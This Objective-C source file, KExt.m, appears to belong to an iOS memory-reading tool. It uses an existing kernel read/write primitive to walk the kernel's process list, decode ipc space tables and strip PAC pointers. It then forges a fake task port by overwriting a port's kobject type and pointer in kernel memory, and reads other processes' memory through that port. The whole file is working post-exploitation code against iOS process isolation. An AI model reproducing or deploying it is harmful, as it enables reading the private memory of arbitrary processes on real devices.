//
//  KExt.m — kernel side of the external reader (see KExt.h).
//

#import "KExt.h"

#import <mach/mach.h>
#import <mach/machine.h>
#import <mach/task_info.h>

// <mach/mach_vm.h> is stubbed out in the iPhoneOS SDK ("#error mach_vm.h
// unsupported"), so the prototype is declared by hand (same trick the
// FilzaJailed27 sources use); the symbol itself is exported by libsystem.
extern kern_return_t vm_read_overwrite(vm_map_t target_task,
                                       vm_address_t address,
                                       vm_size_t size,
                                       vm_address_t data,
                                       vm_size_t *outsize);
#include <sys/sysctl.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>

#import "terminus/krw/krw.h"

// ---------------------------------------------------------------------------
// Offsets (iOS 26/27 XNU layouts, same values the FilzaJailed27 kexploit
// tables use). Every one is validated at runtime and falls back to probing.

#define OFF_PROC_RO_PR_TASK   0x08   // proc_ro -> pr_task
#define OFF_TASK_MAP          0x28   // task -> map (vm_map_t)
#define OFF_TASK_ITK_SPACE    0x310  // task -> itk_space
#define OFF_IPC_SPACE_TABLE   0x48   // ipc_space -> is_table (smr pointer)
#define SIZEOF_IPC_ENTRY      0x18   // sizeof(ipc_entry)
#define OFF_IPC_ENTRY_OBJECT  0x00   // ipc_entry -> ie_object
#define OFF_IPC_PORT_KOBJECT  0x50   // ipc_port -> ip_kobject (probed)
#define OFF_PROC_NAME         0x57d  // proc -> p_name (short lcstring)

#define IO_BITS_KOTYPE        0x000003ffU
#define IKOT_TASK             3

static inline bool is_kptr(uint64_t p) {
    return (p & 0xfffff00000000000ULL) == 0xfffff00000000000ULL;
}

static inline bool is_uptr(uint64_t p) {
    return p >= 0x100000000ULL && p < 0x10000000000ULL;
}

static bool g_pac = false;

static uint64_t __attribute((naked)) xpaci_insn(uint64_t a) {
    asm(".long 0xDAC143E0"); // xpaci x0
    asm("ret");
}

static uint64_t strip_pac(uint64_t a) {
    if (!g_pac) return a;
    if ((a & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL) return a;
    if (is_kptr(a) || is_uptr(a)) return a;
    return xpaci_insn(a);
}

// smr pointer decoding for the ipc space table (see xnu ipc_space.c).
static uint64_t kalloc_array_decode(uint64_t ptr, uint64_t t1sz) {
    uint64_t shift = 64 - t1sz - 1;
    uint64_t zone_mask = 1ULL << shift;
    if (ptr & zone_mask) ptr &= ~0x1FULL;
    else { ptr &= ~0x3FFFULL; ptr |= zone_mask; }
    return ptr;
}

static uint64_t smr_decode(uint64_t value, uint64_t t1sz) {
    uint64_t bits = (2ULL << (62 - t1sz));
    if ((value & bits) == 0) {
        return ((value & (0xFFFFFFFFFFFFC000ULL & ~bits)) | bits);
    }
    return (value & 0xFFFFFFFFFFFFFFE0ULL);
}

// ---------------------------------------------------------------------------

@interface KExt ()
- (uint64_t)k64:(uint64_t)a;
- (uint32_t)k32:(uint64_t)a;
- (BOOL)kernelWrite32:(uint64_t)a value:(uint32_t)v;
- (BOOL)kernelWrite64:(uint64_t)a value:(uint64_t)v;
- (uint64_t)tableForSpace:(uint64_t)space;
- (uint64_t)portObjectForName:(mach_port_name_t)name table:(uint64_t)table;
- (BOOL)findSelfTaskPort:(uint64_t)table;
@end

@implementation KExt {
    BOOL _kernelReady;
    BOOL _taskPortReady;
    uint64_t _selfProc;
    uint64_t _selfTask;
    uint64_t _targetTask;
    pid_t _targetPid;
    uint32_t _fakePortName;
    NSString *_status;
    uint64_t _allproc;
    uint32_t _procPidOff;
    uint32_t _procROOff;
    uint32_t _allprocState;     // 0 = not yet resolved, 1 = ok, 2 = failed
    uint32_t _ipKobjectOff;
    uint32_t _t1sz;
    uint64_t _selfSpace;
    uint32_t _kotypeTask;
    uint32_t _kotypeMask;
    uint64_t _fakePortObj;
    uint32_t _fakeOrigBits;
    uint64_t _fakeOrigKobject;
    BOOL _armed;
    NSArray<NSDictionary *> *_cachedProcs;
}

@synthesize kernelReady = _kernelReady;
@synthesize taskPortReady = _taskPortReady;
@synthesize selfProc = _selfProc;
@synthesize selfTask = _selfTask;
@synthesize targetTask = _targetTask;
@synthesize targetPid = _targetPid;
@synthesize fakePortName = _fakePortName;
@synthesize status = _status;
@synthesize cachedProcs = _cachedProcs;

+ (instancetype)shared {
    static KExt *s;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ s = [KExt new]; });
    return s;
}

- (instancetype)init {
    if ((self = [super init])) {
        uint32_t sub = 0;
        size_t sz = sizeof sub;
        if (sysctlbyname("hw.cpusubtype", &sub, &sz, NULL, 0) == 0) {
            g_pac = (sub == CPU_SUBTYPE_ARM64E);
        }
        _t1sz = 0x19;      // 39-bit VA (A15 / iPhone 13 Pro)
        _ipKobjectOff = OFF_IPC_PORT_KOBJECT;
        _kotypeMask = IO_BITS_KOTYPE;
        _kotypeTask = IKOT_TASK;
        _status = @"idle";
    }
    return self;
}

// MARK: - kernel read helpers

- (BOOL)kernelRead:(uint64_t)kaddr into:(void *)buf length:(size_t)len {
    if (!kaddr || !buf || !len) return NO;
    if (!krw_is_ready()) return NO;
    return krw_kreadbuf(kaddr, buf, len) == KRWStatusOK;
}

- (uint64_t)k64:(uint64_t)a {
    uint64_t v = 0;
    if (![self kernelRead:a into:&v length:8]) return 0;
    return strip_pac(v);
}

- (uint32_t)k32:(uint64_t)a {
    uint32_t v = 0;
    [self kernelRead:a into:&v length:4];
    return v;
}

// MARK: - proc / task discovery

- (BOOL)loadLayout {
    if (_allprocState) return _allprocState == 1;
    KRWProcessLayout layout;
    memset(&layout, 0, sizeof layout);
    if (krw_process_layout(&layout) && layout.allproc) {
        _allproc = layout.allproc + krw_info().kernelSlide;
        _procPidOff = layout.procPidOffset;
        _procROOff = layout.procROOffset;
        _allprocState = 1;
        return YES;
    }
    _allprocState = 2;
    return NO;
}

- (uint64_t)procForPid:(pid_t)pid {
    if (![self loadLayout]) return 0;
    uint64_t head = 0;
    if (![self kernelRead:_allproc into:&head length:8]) return 0;
    head = strip_pac(head);
    uint64_t proc = head;
    int guard = 0;
    while (is_kptr(proc) && guard++ < 4096) {
        uint32_t p = 0;
        if (![self kernelRead:proc + _procPidOff into:&p length:4]) break;
        if ((pid_t)p == pid) return proc;
        uint64_t next = 0;
        if (![self kernelRead:proc into:&next length:8]) break;
        next = strip_pac(next);
        if (next == proc || next == head) break;
        proc = next;
    }
    return 0;
}

- (uint64_t)taskForProc:(uint64_t)proc {
    if (!is_kptr(proc)) return 0;
    uint64_t procRO = 0;
    if (![self kernelRead:proc + _procROOff into:&procRO length:8]) return 0;
    procRO = strip_pac(procRO);
    if (!is_kptr(procRO)) return 0;

    // Primary: proc_ro->pr_task.
    uint64_t task = [self k64:procRO + OFF_PROC_RO_PR_TASK];
    if (is_kptr(task) && is_kptr([self k64:task + OFF_TASK_MAP])) return task;

    // Fallback: scan proc_ro for a kernel pointer that looks like a task.
    for (uint32_t off = 0; off < 0x60; off += 8) {
        uint64_t t = [self k64:procRO + off];
        if (!is_kptr(t)) continue;
        uint64_t map = [self k64:t + OFF_TASK_MAP];
        if (is_kptr(map)) {
            _status = [NSString stringWithFormat:@"task found by probe (proc_ro+0x%x)", off];
            return t;
        }
    }
    return 0;
}

- (NSString *)nameForProc:(uint64_t)proc {
    if (!is_kptr(proc)) return @"";
    char buf[48] = {0};
    if (![self kernelRead:proc + OFF_PROC_NAME into:buf length:31]) return @"";
    buf[31] = 0;
    if (buf[0] < 0x20 || buf[0] >= 0x7f) return @"";
    return @(buf);
}

// MARK: - ipc space / fake task port

- (uint64_t)decodeSpaceTable:(uint64_t)raw t1sz:(uint64_t)t1sz {
    uint64_t v = strip_pac(raw);
    uint64_t t = smr_decode(v, t1sz);
    if (!g_pac) {
        t |= 0xFFFFFF8000000000ULL;
        t = kalloc_array_decode(t, t1sz);
    }
    return t;
}

- (BOOL)tableLooksValid:(uint64_t)table {
    if (!is_kptr(table)) return NO;
    uint64_t e = table + (uint64_t)SIZEOF_IPC_ENTRY * (mach_task_self() >> 8);
    uint64_t obj = [self k64:e + OFF_IPC_ENTRY_OBJECT];
    return is_kptr(obj);
}

- (uint64_t)tableForSpace:(uint64_t)space {
    if (!is_kptr(space)) return 0;
    uint64_t raw = 0;
    if (![self kernelRead:space + OFF_IPC_SPACE_TABLE into:&raw length:8]) return 0;
    uint64_t szs[2] = {_t1sz, 0x11};
    for (int i = 0; i < 2; i++) {
        uint64_t t = [self decodeSpaceTable:raw t1sz:szs[i]];
        if ([self tableLooksValid:t]) return t;
    }
    uint64_t plain = strip_pac(raw);
    if ([self tableLooksValid:plain]) return plain;
    return 0;
}

- (uint64_t)portObjectForName:(mach_port_name_t)name table:(uint64_t)table {
    uint64_t e = table + (uint64_t)SIZEOF_IPC_ENTRY * (name >> 8);
    return [self k64:e + OFF_IPC_ENTRY_OBJECT];
}

- (BOOL)findSelfTaskPort:(uint64_t)table {
    mach_port_name_t selfPort = mach_task_self();
    uint64_t portObj = [self portObjectForName:selfPort table:table];
    if (!is_kptr(portObj)) return NO;

    // Our own task port carries the real IKOT_TASK kobject type: borrow it.
    uint32_t selfBits = [self k32:portObj];
    _kotypeTask = selfBits & _kotypeMask;

    // Discover ip_kobject offset: the task self port's kobject is our task.
    uint64_t head[24];
    if (![self kernelRead:portObj into:head length:sizeof head]) return NO;
    for (int i = 0; i < 24; i++) {
        if (strip_pac(head[i]) == _selfTask) {
            _ipKobjectOff = (uint32_t)(i * 8);
            return YES;
        }
    }
    if ([self k64:portObj + _ipKobjectOff] == _selfTask) return YES;
    return NO;
}

- (BOOL)prepare {
    if (_taskPortReady) return YES;
    if (!krw_is_ready()) {
        _status = @"kernel r/w session is not ready";
        return NO;
    }
    if (![self loadLayout]) {
        _status = @"patchfinder did not return allproc layout";
        return NO;
    }
    _selfProc = [self procForPid:getpid()];
    if (!is_kptr(_selfProc)) {
        _status = @"self proc not found in allproc";
        return NO;
    }
    _selfTask = [self taskForProc:_selfProc];
    if (!is_kptr(_selfTask)) {
        _status = @"self task not resolved";
        return NO;
    }

    // ipc space: try the known offset first, then scan the task struct.
    uint64_t space = [self k64:_selfTask + OFF_TASK_ITK_SPACE];
    uint64_t table = [self tableForSpace:space];
    if (!table) {
        for (uint32_t off = 0x200; off < 0x400; off += 8) {
            uint64_t s = [self k64:_selfTask + off];
            if (!is_kptr(s)) continue;
            table = [self tableForSpace:s];
            if (table) { space = s; break; }
        }
    }
    if (!table) {
        _status = @"ipc space table not resolved";
        return NO;
    }
    _selfSpace = space;
    if (![self findSelfTaskPort:table]) {
        _status = @"task self port not found in ipc table";
        return NO;
    }

    // Allocate the port we will turn into a fake task port.
    mach_port_t fake = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &fake);
    if (kr != KERN_SUCCESS) {
        _status = [NSString stringWithFormat:@"mach_port_allocate failed 0x%x", kr];
        return NO;
    }
    // The allocation may have grown/reallocated the table; re-resolve it.
    table = [self tableForSpace:_selfSpace];
    uint64_t fakeObj = [self portObjectForName:fake table:table];
    if (!is_kptr(fakeObj)) {
        _status = @"fake port object not resolved";
        return NO;
    }
    _fakePortName = fake;
    _fakePortObj = fakeObj;
    _fakeOrigBits = [self k32:fakeObj];
    _fakeOrigKobject = [self k64:fakeObj + _ipKobjectOff];
    _taskPortReady = YES;
    _kernelReady = YES;
    _status = [NSString stringWithFormat:@"port armed (kobject off 0x%x, t1sz %u)",
               _ipKobjectOff, _t1sz];
    return YES;
}

- (BOOL)armForTask:(uint64_t)task {
    if (!_taskPortReady || !is_kptr(task)) return NO;
    if (_armed && _targetTask == task) return YES;
    if (!krw_is_ready()) {
        _status = @"arm: kernel session closed";
        return NO;
    }
    uint32_t bits = (_fakeOrigBits & ~_kotypeMask) | _kotypeTask;
    if (![self kernelWrite32:_fakePortObj value:bits]) return NO;
    if (![self kernelWrite64:_fakePortObj + _ipKobjectOff value:task]) {
        [self kernelWrite32:_fakePortObj value:_fakeOrigBits];
        return NO;
    }
    _targetTask = task;
    _armed = YES;
    _status = [NSString stringWithFormat:@"fake task port -> task 0x%llx", task];
    return YES;
}

- (BOOL)armForPid:(pid_t)pid {
    if (!_taskPortReady) return NO;
    if (_targetPid == pid && _targetTask && _armed) return YES;
    uint64_t proc = [self procForPid:pid];
    if (!proc) return NO;
    uint64_t task = [self taskForProc:proc];
    if (!task) return NO;
    if (![self armForTask:task]) return NO;
    _targetPid = pid;
    return YES;
}

- (void)disarm {
    if (!_armed) return;
    if (krw_is_ready()) {
        [self kernelWrite64:_fakePortObj + _ipKobjectOff value:_fakeOrigKobject];
        [self kernelWrite32:_fakePortObj value:_fakeOrigBits];
    }
    _armed = NO;
}

- (BOOL)kernelWrite32:(uint64_t)a value:(uint32_t)v {
    // Terminus only has exact 64-bit stores: read-modify-write.
    if (!krw_is_ready()) return NO;
    uint64_t old = 0;
    uint64_t base = a & ~7ULL;
    if (![self kernelRead:base into:&old length:8]) return NO;
    uint32_t shift = (uint32_t)((a & 7ULL) * 8);
    uint64_t mask = 0xffffffffULL << shift;
    uint64_t val = (old & ~mask) | (((uint64_t)v) << shift);
    return krw_kwrite64_exact(base, val) == KRWStatusOK;
}

- (BOOL)kernelWrite64:(uint64_t)a value:(uint64_t)v {
    if (!krw_is_ready()) return NO;
    return krw_kwrite64_exact(a, v) == KRWStatusOK;
}

// MARK: - user memory reads through the fake port

- (BOOL)read:(uint64_t)addr into:(void *)buf length:(size_t)len {
    if (!_taskPortReady || !buf || !len || !addr) return NO;
    if (!is_uptr(addr)) return NO;
    vm_size_t got = 0;
    kern_return_t kr = vm_read_overwrite(_fakePortName, (vm_address_t)addr,
                                         (vm_size_t)len, (vm_address_t)buf, &got);
    if (kr == KERN_SUCCESS && got == len) return YES;
    if (got > 0) return YES;             // readable prefix is enough for callers
    if (len <= 64) return NO;
    // Retry page by page so an unmapped tail does not lose the readable part.
    size_t done = 0;
    while (done < len) {
        size_t chunk = (len - done) > 0x4000 ? 0x4000 : (len - done);
        vm_size_t part = 0;
        kern_return_t one = vm_read_overwrite(_fakePortName,
                                              (vm_address_t)(addr + done),
                                              (vm_size_t)chunk,
                                              (vm_address_t)((uint8_t *)buf + done),
                                              &part);
        if (one != KERN_SUCCESS || part == 0) return done > 0;
        done += part;
    }
    return done == len;
}

- (NSArray<NSDictionary *> *)enumerateAllProcs {
    NSMutableArray<NSDictionary *> *out = [NSMutableArray array];
    if (![self loadLayout]) return out;
    uint64_t head = 0;
    if (![self kernelRead:_allproc into:&head length:8]) return out;
    head = strip_pac(head);
    uint64_t proc = head;
    int guard = 0;
    while (is_kptr(proc) && guard++ < 4096) {
        uint32_t p = 0;
        if (![self kernelRead:proc + _procPidOff into:&p length:4]) break;
        if (p > 1) {
            NSString *name = [self nameForProc:proc];
            if (!name.length) name = [NSString stringWithFormat:@"pid %u", p];
            [out addObject:@{@"pid": @((pid_t)p), @"name": name}];
        }
        uint64_t next = 0;
        if (![self kernelRead:proc into:&next length:8]) break;
        next = strip_pac(next);
        if (next == proc || next == head) break;
        proc = next;
    }
    _cachedProcs = [out copy];
    return _cachedProcs;
}

@end
